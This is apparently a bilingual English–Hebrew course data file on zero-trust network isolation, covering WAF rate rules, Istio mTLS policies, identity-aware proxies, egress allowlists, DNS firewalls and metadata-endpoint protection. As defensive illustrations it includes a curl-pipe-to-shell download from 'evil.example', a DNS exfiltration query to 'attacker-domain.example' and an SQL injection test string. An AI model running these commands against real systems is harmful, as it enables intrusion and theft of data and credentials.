  "Statement": { "RateBasedStatement": { "Limit": 100, "EvaluationWindowSec": 300,
    "AggregateKeyType": "IP",
    "ScopeDownStatement": { "ByteMatchStatement": {
      "FieldToMatch": { "UriPath": {} }, "PositionalConstraint": "STARTS_WITH",
      "SearchString": "/api/login",
      "TextTransformations": [{ "Priority": 0, "Type": "NONE" }] } } } },
  "Action": { "Block": {} },
  "VisibilityConfig": { "SampledRequestsEnabled": true,
    "CloudWatchMetricsEnabled": true, "MetricName": "login-rate" } }</pre>
<blockquote>⚠️ טיפ לפרודקשן: כל חוק WAF חדש מתחיל במצב <strong>Count</strong> לכמה ימים, ומסתכלים מה הוא היה חוסם. חוקים מנוהלים מסמנים תעבורה אמיתית לעתים קרובות באופן מפתיע (גופי JSON גדולים, העלאות ב-base64), ו-WAF שחוסם את ה-checkout שלך הוא השבתה שגרמת לעצמך.</blockquote>`
        )
      },
      {
        h: T("Inside: mTLS, SPIFFE identities and AuthorizationPolicy", "בפנים: mTLS, זהויות SPIFFE ו-AuthorizationPolicy"),
        body: T(
          `<p>East-west, a service mesh gives every workload a certificate whose identity is a <strong>SPIFFE ID</strong> derived from its Kubernetes service account: <code>spiffe://cluster.local/ns/checkout/sa/api</code>. Certificates are short-lived (Istio's default is 24 hours) and rotated automatically. With mTLS, every connection proves both sides' identity, and traffic is encrypted.</p>
<pre># 1. Require mTLS for the whole namespace (reject plaintext)
apiVersion: security.istio.io/v1
kind: PeerAuthentication
metadata: { name: default, namespace: payments }
spec:
  mtls: { mode: STRICT }
---
# 2. Default deny for the namespace: an ALLOW policy with no rules matches nothing
apiVersion: security.istio.io/v1
kind: AuthorizationPolicy
metadata: { name: allow-nothing, namespace: payments }
spec: {}
---
# 3. Exactly one caller, exactly one operation
apiVersion: security.istio.io/v1
kind: AuthorizationPolicy
metadata: { name: ledger-entries, namespace: payments }
spec:
  selector: { matchLabels: { app: ledger } }
  action: ALLOW
  rules:
  - from: [{ source: { principals: ["cluster.local/ns/checkout/sa/api"] } }]
    to:   [{ operation: { methods: ["POST"], paths: ["/v1/entries"] } }]</pre>
<p>Note what's <em>not</em> in this policy: no IPs, no CIDRs. If checkout moves to another node, scales to 50 replicas or gets a new IP range, the policy stays correct. If the <code>reports</code> service is compromised, it holds the wrong certificate and gets denied, even though it sits in an allowed subnet.</p>
<p>Policy actions are evaluated in order: <code>CUSTOM</code> (external authz), then <code>DENY</code>, then <code>ALLOW</code>. In Istio <strong>ambient mode</strong>, the node-level ztunnel enforces L4 identity policy; L7 rules (methods, paths) need a <strong>waypoint</strong> proxy for that namespace or service.</p>`,
          `<p>ב-east-west, service mesh נותן לכל workload תעודה שהזהות שלה היא <strong>SPIFFE ID</strong>, שנגזר מה-service account שלו ב-Kubernetes: <code>spiffe://cluster.local/ns/checkout/sa/api</code>. התעודות קצרות-חיים (ברירת המחדל ב-Istio היא 24 שעות) ומתחלפות אוטומטית. עם mTLS, כל חיבור מוכיח את הזהות של שני הצדדים, והתעבורה מוצפנת.</p>
<pre># 1. Require mTLS for the whole namespace (reject plaintext)
apiVersion: security.istio.io/v1
kind: PeerAuthentication
metadata: { name: default, namespace: payments }
spec:
  mtls: { mode: STRICT }
---
# 2. Default deny for the namespace: an ALLOW policy with no rules matches nothing
apiVersion: security.istio.io/v1
kind: AuthorizationPolicy
metadata: { name: allow-nothing, namespace: payments }
spec: {}
---
# 3. Exactly one caller, exactly one operation
apiVersion: security.istio.io/v1
kind: AuthorizationPolicy
metadata: { name: ledger-entries, namespace: payments }
spec:
  selector: { matchLabels: { app: ledger } }
  action: ALLOW
  rules:
  - from: [{ source: { principals: ["cluster.local/ns/checkout/sa/api"] } }]
    to:   [{ operation: { methods: ["POST"], paths: ["/v1/entries"] } }]</pre>
<p>שים לב מה <em>לא</em> נמצא ב-policy הזה: אין כתובות IP, אין CIDRs. אם checkout עובר ל-node אחר, גדל ל-50 replicas או מקבל טווח IP חדש, ה-policy נשאר נכון. אם שירות ה-<code>reports</code> נפרץ, יש לו את התעודה הלא נכונה והוא נדחה, למרות שהוא יושב ב-subnet מותר.</p>
<p>הפעולות של ה-policies נבדקות לפי סדר: <code>CUSTOM</code> (authz חיצוני), אחר כך <code>DENY</code>, ואז <code>ALLOW</code>. ב-<strong>ambient mode</strong> של Istio, ה-ztunnel ברמת ה-node אוכף policy של זהות ב-L4; חוקי L7 (methods, paths) צריכים proxy מסוג <strong>waypoint</strong> ל-namespace או לשירות.</p>`
        )
      },
      {
        h: T("Humans: identity-aware proxies instead of VPNs", "בני אדם: identity-aware proxies במקום VPN"),
        body: T(
          `<p>A classic VPN drops an engineer's laptop <em>into</em> the network: once connected, everything routable is reachable. That's the castle-and-moat model zero trust replaces. An <strong>identity-aware proxy</strong> (Google Cloud IAP, Cloudflare Access, Azure Entra Application Proxy, Teleport, Pomerium) sits in front of each internal app and decides per request:</p>
<ul>
<li>who you are (SSO + MFA),</li>
<li>from what device (managed, patched, disk encrypted),</li>
<li>whether you may open <em>this</em> app (group membership, time-bound access).</li>
</ul>
<p>The app itself has no public exposure; only the proxy can reach it. The same idea covers SSH and databases: <code>gcloud compute ssh vm-1 --tunnel-through-iap</code>, AWS SSM Session Manager, Teleport. Nobody needs a network-level path into prod; every session is tied to a person and logged.</p>
<blockquote>💡 Real world: Google's BeyondCorp papers describe moving all employees off the privileged corporate network so internal apps are reached the same way from the office and from a café. The network location stopped mattering; the device and the user started to.</blockquote>`,
          `<p>VPN קלאסי מכניס את הלפטופ של המהנדס <em>לתוך</em> הרשת: ברגע שהתחברת, כל מה שיש אליו route נגיש. זה מודל הטירה והחפיר ש-zero trust מחליף. <strong>Identity-aware proxy</strong> (Google Cloud IAP, Cloudflare Access, Azure Entra Application Proxy, Teleport, Pomerium) יושב לפני כל אפליקציה פנימית ומחליט על כל בקשה:</p>
<ul>
<li>מי אתה (SSO עם MFA),</li>
<li>מאיזה מכשיר (מנוהל, מעודכן, עם דיסק מוצפן),</li>
<li>האם מותר לך לפתוח את האפליקציה <em>הזו</em> (חברות בקבוצה, גישה מוגבלת בזמן).</li>
</ul>
<p>לאפליקציה עצמה אין חשיפה ציבורית; רק ה-proxy מגיע אליה. אותו רעיון מכסה SSH ומסדי נתונים: <code>gcloud compute ssh vm-1 --tunnel-through-iap</code>, AWS SSM Session Manager, Teleport. אף אחד לא צריך מסלול ברמת הרשת לתוך prod; כל session קשור לאדם ונרשם ללוג.</p>
<blockquote>💡 מהשטח: המאמרים של Google על BeyondCorp מתארים איך הוציאו את כל העובדים מהרשת הארגונית המועדפת, כך שמגיעים לאפליקציות פנימיות באותה דרך מהמשרד ומבית קפה. המיקום ברשת הפסיק להיות חשוב; המכשיר והמשתמש התחילו להיות חשובים.</blockquote>`
        )
      },
      {
        h: T("Prove it: the right identity gets 200, everyone else 403", "להוכיח שזה עובד: הזהות הנכונה מקבלת 200, כל השאר 403"),
        body: T(
          `<p>L7 tests have a nice property: denials are explicit, so you can assert on the exact response.</p>
<pre># allowed identity: from a checkout pod (sa/api)                       MUST SUCCEED
$ kubectl exec -n checkout deploy/api -c api -- \\
    curl -s -o /dev/null -w '%{http_code}\\n' -X POST http://ledger.payments:8080/v1/entries
201

# right identity, wrong operation                                       MUST FAIL
$ kubectl exec -n checkout deploy/api -c api -- \\
    curl -s -w '\\n%{http_code}\\n' -X DELETE http://ledger.payments:8080/v1/entries/42
RBAC: access denied
403

# wrong identity: from reports                                          MUST FAIL
$ kubectl exec -n reports deploy/reports -- \\
    curl -s -w '\\n%{http_code}\\n' -X POST http://ledger.payments:8080/v1/entries
RBAC: access denied
403

# plaintext from a pod outside the mesh (no sidecar / not enrolled)     MUST FAIL
$ kubectl run nomesh -n default --rm -it --restart=Never --image=curlimages/curl -- \\
    curl -s -m 3 http://ledger.payments:8080/v1/entries
curl: (56) Recv failure: Connection reset by peer      # STRICT mTLS rejected plaintext</pre>
<p><code>RBAC: access denied</code> is the response Envoy returns when an Istio AuthorizationPolicy denies a request. Then confirm config, not just behavior: <code>istioctl x authz check deploy/ledger -n payments</code> lists the policies applied to that workload. At the edge, test the WAF the same way: a request with <code>' OR 1=1--</code> in a query parameter must get the WAF's 403, and the sampled requests in the WAF console must show which rule matched.</p>`,
          `<p>לבדיקות L7 יש תכונה נחמדה: הדחיות מפורשות, אז אפשר לבדוק את התשובה המדויקת.</p>
<pre># allowed identity: from a checkout pod (sa/api)                       MUST SUCCEED
$ kubectl exec -n checkout deploy/api -c api -- \\
    curl -s -o /dev/null -w '%{http_code}\\n' -X POST http://ledger.payments:8080/v1/entries
201

# right identity, wrong operation                                       MUST FAIL
$ kubectl exec -n checkout deploy/api -c api -- \\
    curl -s -w '\\n%{http_code}\\n' -X DELETE http://ledger.payments:8080/v1/entries/42
RBAC: access denied
403

# wrong identity: from reports                                          MUST FAIL
$ kubectl exec -n reports deploy/reports -- \\
    curl -s -w '\\n%{http_code}\\n' -X POST http://ledger.payments:8080/v1/entries
RBAC: access denied
403

# plaintext from a pod outside the mesh (no sidecar / not enrolled)     MUST FAIL
$ kubectl run nomesh -n default --rm -it --restart=Never --image=curlimages/curl -- \\
    curl -s -m 3 http://ledger.payments:8080/v1/entries
curl: (56) Recv failure: Connection reset by peer      # STRICT mTLS rejected plaintext</pre>
<p><code>RBAC: access denied</code> היא התשובה ש-Envoy מחזיר כש-AuthorizationPolicy של Istio דוחה בקשה. אחר כך מוודאים את הקונפיגורציה, לא רק את ההתנהגות: <code>istioctl x authz check deploy/ledger -n payments</code> מציג את ה-policies שחלים על ה-workload הזה. בקצה, בודקים את ה-WAF באותה דרך: בקשה עם <code>' OR 1=1--</code> בפרמטר של ה-query חייבת לקבל את ה-403 של ה-WAF, וה-sampled requests בקונסול של ה-WAF צריכים להראות איזה חוק תפס.</p>`
        )
      }
    ],
    diagram: `  user --HTTPS--> [WAF] --> [API gateway: JWT, scopes, quotas] --> [checkout]
  engineer --SSO+MFA+device--> [identity-aware proxy] --> internal app (no VPN)

  [checkout  sa/api ] ==mTLS, cert spiffe://cluster.local/ns/checkout/sa/api==> [ledger]
                                     AuthorizationPolicy: ALLOW POST /v1/entries
  [reports sa/reports] ==mTLS==> [ledger]  -> 403 RBAC: access denied
  [no-mesh pod] --plaintext--> [ledger]    -> reset (PeerAuthentication STRICT)`,
    handsOn: [
      { cmd: "kubectl get peerauthentication,authorizationpolicy -A", what: T("Inventory mesh security config. A namespace with no PeerAuthentication may still accept plaintext (PERMISSIVE is the default).", "מלאי של קונפיגורציית האבטחה של ה-mesh. Namespace בלי PeerAuthentication עשוי עדיין לקבל plaintext (PERMISSIVE הוא ברירת המחדל).") },
      { cmd: "istioctl x authz check deploy/ledger -n payments", what: T("Show the authorization policies Envoy actually applies to this workload, in evaluation order.", "להציג את ה-authorization policies ש-Envoy באמת מחיל על ה-workload הזה, לפי סדר הבדיקה.") },
      { cmd: "kubectl exec -n reports deploy/reports -- curl -s -w '\\n%{http_code}\\n' -X POST http://ledger.payments:8080/v1/entries", what: T("Call from the wrong identity: expect 'RBAC: access denied' and 403.", "קריאה מהזהות הלא נכונה: מצפים ל-'RBAC: access denied' ול-403.") },
      { cmd: "istioctl proxy-config secret deploy/checkout-api -n checkout -o json | grep -o 'spiffe://[^\"]*' | sort -u", what: T("See the SPIFFE identity in the workload's certificate, the exact string your policies must reference.", "לראות את זהות ה-SPIFFE בתעודה של ה-workload, המחרוזת המדויקת שה-policies שלך צריכים להפנות אליה.") }
    ],
    mnemonic: T(
      "\"Who, what, prove it\": mTLS tells you who, AuthorizationPolicy decides what, and a 403 with 'RBAC: access denied' proves it. Edge: WAF filters bad requests, gateway filters bad callers.",
      "\"מי, מה, תוכיח\": mTLS אומר מי, AuthorizationPolicy מחליט מה, ו-403 עם 'RBAC: access denied' מוכיח. בקצה: WAF מסנן בקשות רעות, gateway מסנן callers רעים."
    ),
    pitfalls: [
      T("Leaving mTLS in PERMISSIVE mode forever after migration. Plaintext callers (or attackers) bypass identity checks entirely.", "להשאיר mTLS במצב PERMISSIVE לתמיד אחרי המיגרציה. Callers ב-plaintext (או תוקפים) עוקפים לגמרי את בדיקות הזהות."),
      T("Writing a DENY policy and assuming everything else is denied. Without an ALLOW policy on the workload, everything not explicitly denied is allowed.", "לכתוב DENY policy ולהניח שכל השאר חסום. בלי ALLOW policy על ה-workload, כל מה שלא נחסם במפורש מותר."),
      T("In Istio ambient mode, writing L7 rules (paths, methods) without deploying a waypoint: ztunnel only enforces L4, so the L7 parts don't take effect as you expect.", "ב-ambient mode של Istio, לכתוב חוקי L7 (paths, methods) בלי לפרוס waypoint: ה-ztunnel אוכף רק L4, אז החלקים של L7 לא עובדים כמו שאתה מצפה."),
      T("Turning a WAF managed rule set straight to Block in production, without a Count period.", "להעביר סט חוקים מנוהל של WAF ישר ל-Block בפרודקשן, בלי תקופת Count.")
    ],
    interview: [
      {
        q: T("Your NetworkPolicy already allows only checkout to reach ledger:8080. Why add a mesh AuthorizationPolicy?", "ה-NetworkPolicy שלך כבר מאפשרת רק ל-checkout להגיע ל-ledger:8080. למה להוסיף AuthorizationPolicy של mesh?"),
        a: T("NetworkPolicy decides on labels and IPs at L4; it can't distinguish GET from POST, and it trusts any Pod that carries the right label. AuthorizationPolicy decides on a cryptographic identity proven by mTLS and on method/path, and the traffic is encrypted. They fail independently: a mislabeled Pod passes NetworkPolicy but not mTLS identity, and a CNI bug doesn't disable mesh authz.", "NetworkPolicy מחליטה לפי labels ו-IPs ב-L4; היא לא יודעת להבדיל בין GET ל-POST, והיא סומכת על כל Pod שנושא את ה-label הנכון. AuthorizationPolicy מחליט לפי זהות קריפטוגרפית שהוכחה עם mTLS ולפי method ו-path, והתעבורה מוצפנת. הם נכשלים באופן בלתי תלוי: Pod עם label שגוי עובר את ה-NetworkPolicy אבל לא את זהות ה-mTLS, ובאג ב-CNI לא מכבה את ה-authz של ה-mesh.")
      },
      {
        q: T("How would you replace the corporate VPN for internal tools?", "איך היית מחליף את ה-VPN הארגוני לכלים פנימיים?"),
        a: T("Put each internal app behind an identity-aware proxy (IAP, Cloudflare Access, Teleport) that checks SSO with MFA, device posture and group membership per request; remove the apps' direct network exposure; use SSM/IAP tunnels for SSH and DB access with session logging; migrate app by app and keep the VPN only for a shrinking set of legacy systems.", "לשים כל אפליקציה פנימית מאחורי identity-aware proxy (IAP, Cloudflare Access, Teleport) שבודק SSO עם MFA, מצב המכשיר וחברות בקבוצה בכל בקשה; להסיר את החשיפה הישירה של האפליקציות לרשת; להשתמש ב-tunnels של SSM או IAP ל-SSH ולגישה ל-DB, עם תיעוד של ה-sessions; לעבור אפליקציה אחרי אפליקציה, ולהשאיר את ה-VPN רק לקבוצה שהולכת וקטנה של מערכות legacy.")
      }
    ],
    quiz: [
      {
        q: T("What does an Istio AuthorizationPolicy with `spec: {}` in a namespace do?", "מה עושה AuthorizationPolicy של Istio עם `spec: {}` ב-namespace?"),
        options: [T("Allows everything", "מאפשר הכול"), T("Denies all requests to workloads in the namespace (ALLOW with no rules matches nothing)", "חוסם את כל הבקשות ל-workloads ב-namespace (ALLOW בלי חוקים לא תופס כלום)"), T("Nothing, it's ignored", "כלום, מתעלמים ממנו"), T("Enables mTLS", "מפעיל mTLS")],
        answer: 1,
        explain: T("The default action is ALLOW; with no rules, no request matches, so with an ALLOW policy present everything else is denied.", "פעולת ברירת המחדל היא ALLOW; בלי חוקים, אף בקשה לא תופסת, וכשיש ALLOW policy כל השאר נחסם.")
      },
      {
        q: T("A call from the reports service to ledger returns 403 'RBAC: access denied'. Which layer denied it?", "קריאה משירות ה-reports ל-ledger מחזירה 403 'RBAC: access denied'. איזו שכבה דחתה?"),
        options: [T("A security group", "Security group"), T("Kubernetes RBAC on the API server", "RBAC של Kubernetes ב-API server"), T("The mesh proxy enforcing an AuthorizationPolicy", "ה-proxy של ה-mesh שאוכף AuthorizationPolicy"), T("The WAF", "ה-WAF")],
        answer: 2,
        explain: T("That body comes from Envoy's RBAC filter, which Istio configures from AuthorizationPolicy. It's unrelated to Kubernetes API RBAC despite the name.", "הגוף הזה מגיע מ-RBAC filter של Envoy, ש-Istio מגדיר מתוך AuthorizationPolicy. אין לו קשר ל-RBAC של ה-API של Kubernetes, למרות השם.")
      },
      {
        q: T("Which policy reference survives scaling, rescheduling and IP changes best?", "איזו הפניה ב-policy שורדת הכי טוב scaling, תזמון מחדש ושינויי IP?"),
        options: [T("A /32 pod IP", "IP של Pod בתור /32"), T("The node subnet CIDR", "ה-CIDR של ה-subnet של ה-nodes"), T("A SPIFFE identity like cluster.local/ns/checkout/sa/api", "זהות SPIFFE כמו cluster.local/ns/checkout/sa/api"), T("The NAT gateway IP", "ה-IP של ה-NAT gateway")],
        answer: 2,
        explain: T("Identity comes from the service account and is proven by the certificate, independent of where or how many replicas run.", "הזהות מגיעה מה-service account ומוכחת על ידי התעודה, בלי קשר לאיפה או לכמה replicas רצים.")
      }
    ],
    related: ["istio-in-production", "staff-service-mesh", "staff-zero-trust-secrets", "arch-api-gateway", "net-http-tls", "iso-4-k8s-networkpolicy"]
  });

  // ------------------------------------------------------------------ iso-7: egress
  INFRA.lessons.push({
    id: "iso-7-egress",
    track: "networking",
    order: 147,
    icon: "📤",
    level: 3,
    minutes: 15,
    title: T("Isolation step 7: egress control (allowlists, DNS firewall, exfiltration, metadata)", "בידוד שלב 7: בקרת egress (allowlists, DNS firewall, הוצאת מידע, metadata)"),
    tldr: T(
      "Attackers need to get out: to download tools, call their command server and ship your data. Route all outbound traffic through one controlled exit (egress firewall or proxy with an FQDN allowlist), filter DNS too because DNS itself can carry data out, and block the cloud metadata endpoint 169.254.169.254 from workloads that don't need it.",
      "תוקפים צריכים לצאת החוצה: להוריד כלים, להתקשר לשרת הפיקוד שלהם ולשלוח את ה-data שלך. מנתבים את כל התעבורה היוצאת דרך יציאה אחת מבוקרת (egress firewall או proxy עם allowlist של FQDNs), מסננים גם DNS כי ה-DNS עצמו יכול להוציא data, וחוסמים את ה-metadata endpoint של הענן 169.254.169.254 ל-workloads שלא צריכים אותו."
    ),
    analogy: T(
      "Most buildings check badges at the entrance and let anyone walk out carrying anything. Egress control is the guard at the exit who checks the delivery list: this truck may go to the bank and to the post office, nowhere else, and every box is logged. DNS exfiltration is someone reading secrets aloud through the lobby intercom; the metadata endpoint is the master key hanging on a hook inside every office.",
      "רוב הבניינים בודקים תגים בכניסה, ונותנים לכל אחד לצאת עם מה שהוא רוצה. בקרת egress היא השומר ביציאה שבודק את רשימת המשלוחים: המשאית הזו יכולה לנסוע לבנק ולדואר, ולשום מקום אחר, וכל ארגז נרשם. הוצאת data דרך DNS היא מישהו שמקריא סודות דרך האינטרקום בלובי; וה-metadata endpoint הוא המפתח הראשי שתלוי על וו בתוך כל משרד."
    ),
    sections: [
      {
        h: T("Why outbound matters as much as inbound", "למה יציאה חשובה כמו כניסה"),
        body: T(
          `<p>Almost every real attack chain has an egress step:</p>
<ol>
<li><strong>Tooling</strong>: <code>curl https://evil.example/x.sh | sh</code> after an RCE.</li>
<li><strong>Command and control (C2)</strong>: the implant calls home over HTTPS every 60 seconds for instructions.</li>
<li><strong>Exfiltration</strong>: the database dump goes to a cloud bucket, a paste site, or out through DNS.</li>
</ol>
<p>NAT (step 2) allows all three: any destination, any port. The fix is a <strong>default-deny egress</strong> with an allowlist of the destinations your workloads really need, which for a typical service is a short list: your payment provider, your email API, a package mirror, the cloud's own APIs (better through private endpoints, step 5), and observability SaaS.</p>
<p>A blocked egress attempt is also one of the best <strong>detection signals</strong> you can get: production servers have no reason to call a random domain registered last week. Log every denial and alert on new ones.</p>`,
          `<p>כמעט בכל שרשרת התקפה אמיתית יש שלב של egress:</p>
<ol>
<li><strong>כלים</strong>: <code>curl https://evil.example/x.sh | sh</code> אחרי RCE.</li>
<li><strong>Command and control (C2)</strong>: ה-implant מתקשר הביתה ב-HTTPS כל 60 שניות כדי לקבל הוראות.</li>
<li><strong>הוצאת מידע (exfiltration)</strong>: ה-dump של ה-DB נשלח ל-bucket בענן, לאתר paste, או החוצה דרך DNS.</li>
</ol>
<p>NAT (שלב 2) מרשה את שלושתם: כל יעד, כל port. התיקון הוא <strong>default deny ל-egress</strong> עם allowlist של היעדים שה-workloads שלך באמת צריכים, ולשירות טיפוסי זו רשימה קצרה: ספק התשלומים, ה-API של המיילים, mirror של חבילות, ה-APIs של הענן עצמו (עדיף דרך private endpoints, שלב 5), ו-SaaS של observability.</p>
<p>ניסיון egress שנחסם הוא גם אחד מסיגנלי ה-<strong>זיהוי</strong> הכי טובים שיש: לשרתי פרודקשן אין שום סיבה לפנות ל-domain אקראי שנרשם בשבוע שעבר. רושמים כל חסימה ללוג ומתריעים על חדשות.</p>`
        )
      },
      {
        h: T("One exit, by name: egress firewalls and proxies", "יציאה אחת, לפי שם: egress firewalls ו-proxies"),
        body: T(
          `<p>IP allowlists don't work for SaaS (their IPs change constantly behind CDNs), so egress control filters by <strong>domain name</strong>, using the TLS SNI or the HTTP Host header:</p>
<ul>
<li><strong>Managed firewalls</strong>: AWS Network Firewall (domain lists, Suricata-compatible rules), Azure Firewall (application rules with FQDNs and FQDN tags), GCP Cloud NGFW / Secure Web Proxy. Route the private subnets' <code>0.0.0.0/0</code> to the firewall, and the firewall to NAT.</li>
<li><strong>Explicit proxy</strong>: Squid or Envoy with an allowlist; workloads get <code>HTTPS_PROXY</code>. Simple and cheap, but anything that ignores the proxy variable must be blocked at L4 anyway.</li>
<li><strong>In Kubernetes</strong>: Cilium <code>toFQDNs</code> (step 4), or an Istio egress gateway with <code>outboundTrafficPolicy: REGISTRY_ONLY</code> so only declared <code>ServiceEntry</code> hosts are reachable.</li>
</ul>
<pre># AWS Network Firewall: stateful domain allowlist (rule group, excerpt)
RulesSource:
  RulesSourceList:
    GeneratedRulesType: ALLOWLIST
    TargetTypes: [TLS_SNI, HTTP_HOST]
    Targets:
      - api.stripe.com
      - .sendgrid.net          # leading dot = domain and subdomains
      - pypi.org
      - files.pythonhosted.org

# Squid equivalent
acl allowed dstdomain api.stripe.com .sendgrid.net pypi.org files.pythonhosted.org
http_access allow CONNECT allowed
http_access deny all</pre>
<blockquote>⚠️ Production tip: SNI filtering trusts what the client says. A determined attacker can send an allowed SNI to a different IP (domain fronting style tricks). Stronger setups also check that the destination IP matches the domain's DNS answer, or use a TLS-inspecting proxy for high-risk zones. For most teams, a plain FQDN allowlist still removes the bulk of the risk.</blockquote>`,
          `<p>Allowlists לפי IP לא עובדים ל-SaaS (כתובות ה-IP שלהם משתנות כל הזמן מאחורי CDNs), אז בקרת egress מסננת לפי <strong>שם domain</strong>, בעזרת ה-SNI של TLS או ה-Host header של HTTP:</p>
<ul>
<li><strong>Firewalls מנוהלים</strong>: AWS Network Firewall (רשימות domain, חוקים תואמי Suricata), Azure Firewall (application rules עם FQDNs ו-FQDN tags), GCP Cloud NGFW ו-Secure Web Proxy. מנתבים את ה-<code>0.0.0.0/0</code> של ה-subnets הפרטיים ל-firewall, ואת ה-firewall ל-NAT.</li>
<li><strong>Proxy מפורש</strong>: Squid או Envoy עם allowlist; ה-workloads מקבלים <code>HTTPS_PROXY</code>. פשוט וזול, אבל כל מה שמתעלם ממשתנה ה-proxy צריך להיחסם ממילא ב-L4.</li>
<li><strong>ב-Kubernetes</strong>: <code>toFQDNs</code> של Cilium (שלב 4), או egress gateway של Istio עם <code>outboundTrafficPolicy: REGISTRY_ONLY</code>, כך שרק hosts שהוגדרו ב-<code>ServiceEntry</code> נגישים.</li>
</ul>
<pre># AWS Network Firewall: stateful domain allowlist (rule group, excerpt)
RulesSource:
  RulesSourceList:
    GeneratedRulesType: ALLOWLIST
    TargetTypes: [TLS_SNI, HTTP_HOST]
    Targets:
      - api.stripe.com
      - .sendgrid.net          # leading dot = domain and subdomains
      - pypi.org
      - files.pythonhosted.org

# Squid equivalent
acl allowed dstdomain api.stripe.com .sendgrid.net pypi.org files.pythonhosted.org
http_access allow CONNECT allowed
http_access deny all</pre>
<blockquote>⚠️ טיפ לפרודקשן: סינון לפי SNI סומך על מה שה-client אומר. תוקף נחוש יכול לשלוח SNI מותר ל-IP אחר (טריקים בסגנון domain fronting). הגדרות חזקות יותר בודקות גם שה-IP של היעד תואם לתשובת ה-DNS של ה-domain, או משתמשות ב-proxy שעושה TLS inspection לאזורים בסיכון גבוה. לרוב הצוותים, allowlist פשוט של FQDNs עדיין מוריד את רוב הסיכון.</blockquote>`
        )
      },
      {
        h: T("DNS: the exit everyone forgets", "DNS: היציאה שכולם שוכחים"),
        body: T(
          `<p>Even with zero internet egress, a workload can usually resolve any name, and the resolver forwards the query to the internet for it. That makes DNS a covert channel:</p>
<pre># exfiltration: data encoded in subdomains of a domain the attacker controls
$ dig +short TXT aGVsbG8gc2VjcmV0.c2-1.attacker-domain.example
# the attacker's authoritative server logs "aGVsbG8gc2VjcmV0" = base64("hello secret")</pre>
<p>Controls:</p>
<ul>
<li><strong>DNS firewall</strong>: AWS Route 53 Resolver DNS Firewall, Azure DNS security policy, Cloudflare Gateway, or CoreDNS / Unbound with policies. Block known-bad and newly registered domains, or go further and allowlist only domains your workloads need. Actions are typically ALLOW, BLOCK (NXDOMAIN or a fixed answer) and ALERT.</li>
<li><strong>Force DNS through your resolver</strong>: block outbound 53 (UDP and TCP) and DNS-over-HTTPS endpoints from workloads, so nobody uses <code>8.8.8.8</code> directly.</li>
<li><strong>Log queries</strong>: Route 53 Resolver query logs or CoreDNS logs. Long random-looking labels and high query volume to one domain are classic exfiltration signatures.</li>
</ul>
<pre>aws route53resolver create-firewall-rule \\
  --firewall-rule-group-id rslvr-frg-0abc --firewall-domain-list-id rslvr-fdl-allow \\
  --priority 100 --action ALLOW --name allow-known
aws route53resolver create-firewall-rule \\
  --firewall-rule-group-id rslvr-frg-0abc --firewall-domain-list-id rslvr-fdl-all \\
  --priority 200 --action BLOCK --block-response NXDOMAIN --name block-rest</pre>`,
          `<p>גם בלי שום egress לאינטרנט, workload בדרך כלל יכול לעשות resolve לכל שם, וה-resolver מעביר את השאילתה לאינטרנט בשבילו. זה הופך את ה-DNS לערוץ סמוי:</p>
<pre># exfiltration: data encoded in subdomains of a domain the attacker controls
$ dig +short TXT aGVsbG8gc2VjcmV0.c2-1.attacker-domain.example
# the attacker's authoritative server logs "aGVsbG8gc2VjcmV0" = base64("hello secret")</pre>
<p>בקרות:</p>
<ul>
<li><strong>DNS firewall</strong>: Route 53 Resolver DNS Firewall ב-AWS, DNS security policy ב-Azure, Cloudflare Gateway, או CoreDNS ו-Unbound עם policies. חוסמים domains זדוניים מוכרים ו-domains שנרשמו לאחרונה, או הולכים רחוק יותר ומאפשרים רק domains שה-workloads צריכים. הפעולות בדרך כלל הן ALLOW, BLOCK (עם NXDOMAIN או תשובה קבועה) ו-ALERT.</li>
<li><strong>להכריח DNS לעבור דרך ה-resolver שלך</strong>: לחסום יציאה ל-53 (UDP ו-TCP) ול-endpoints של DNS-over-HTTPS מה-workloads, כך שאף אחד לא משתמש ב-<code>8.8.8.8</code> ישירות.</li>
<li><strong>לרשום שאילתות ללוג</strong>: query logs של Route 53 Resolver או לוגים של CoreDNS. Labels ארוכים שנראים אקראיים, והרבה שאילתות ל-domain אחד, הם חתימות קלאסיות של הוצאת data.</li>
</ul>
<pre>aws route53resolver create-firewall-rule \\
  --firewall-rule-group-id rslvr-frg-0abc --firewall-domain-list-id rslvr-fdl-allow \\
  --priority 100 --action ALLOW --name allow-known
aws route53resolver create-firewall-rule \\
  --firewall-rule-group-id rslvr-frg-0abc --firewall-domain-list-id rslvr-fdl-all \\
  --priority 200 --action BLOCK --block-response NXDOMAIN --name block-rest</pre>`
        )
      },
      {
        h: T("The metadata endpoint: 169.254.169.254", "ה-metadata endpoint: 169.254.169.254"),
        body: T(
          `<p>Every major cloud serves instance metadata, including <strong>temporary credentials of the instance's role</strong>, on the link-local address <code>169.254.169.254</code>. Any process that can send an HTTP request to it can read them, including a Pod on that node or an SSRF bug in your app. That's how the 2019 Capital One breach turned one SSRF into 700+ S3 buckets.</p>
<table>
<tr><th>Cloud</th><th>Protection built in</th><th>What you add</th></tr>
<tr><td>AWS</td><td>IMDSv2: a session token obtained with a PUT, plus a hop limit</td><td>Require IMDSv2 (<code>HttpTokens=required</code>), hop limit 1 so containers in their own network namespace can't reach it</td></tr>
<tr><td>Azure</td><td>requires header <code>Metadata: true</code>, rejects requests with <code>X-Forwarded-For</code></td><td>Managed identity scoped tightly; block the IP from Pods that don't need it</td></tr>
<tr><td>GCP</td><td>requires header <code>Metadata-Flavor: Google</code></td><td>GKE Workload Identity Federation (metadata server per Pod)</td></tr>
</table>
<p>In Kubernetes, also block it at the network layer for ordinary Pods, and give them their own identity instead (IRSA / EKS Pod Identity, Azure Workload Identity, GKE Workload Identity):</p>
<pre>apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: { name: deny-metadata, namespace: shop }
spec:
  podSelector: {}
  policyTypes: [Egress]
  egress:
  - to:
    - ipBlock:
        cidr: 0.0.0.0/0
        except: [169.254.169.254/32]</pre>
<p>This one policy allows all other egress (combine it with your real egress policies); its job is the <code>except</code>. Cluster-wide CRDs (Calico GlobalNetworkPolicy, CiliumClusterwideNetworkPolicy) are better here, because a namespace owner can't forget them.</p>`,
          `<p>כל ענן גדול מגיש metadata של ה-instance, כולל <strong>credentials זמניים של ה-role של ה-instance</strong>, בכתובת ה-link-local <code>169.254.169.254</code>. כל תהליך שיכול לשלוח אליה בקשת HTTP יכול לקרוא אותם, כולל Pod על ה-node הזה או באג SSRF באפליקציה שלך. ככה בפריצה ל-Capital One ב-2019, SSRF אחד הפך ל-700+ buckets של S3.</p>
<table>
<tr><th>ענן</th><th>הגנה מובנית</th><th>מה אתה מוסיף</th></tr>
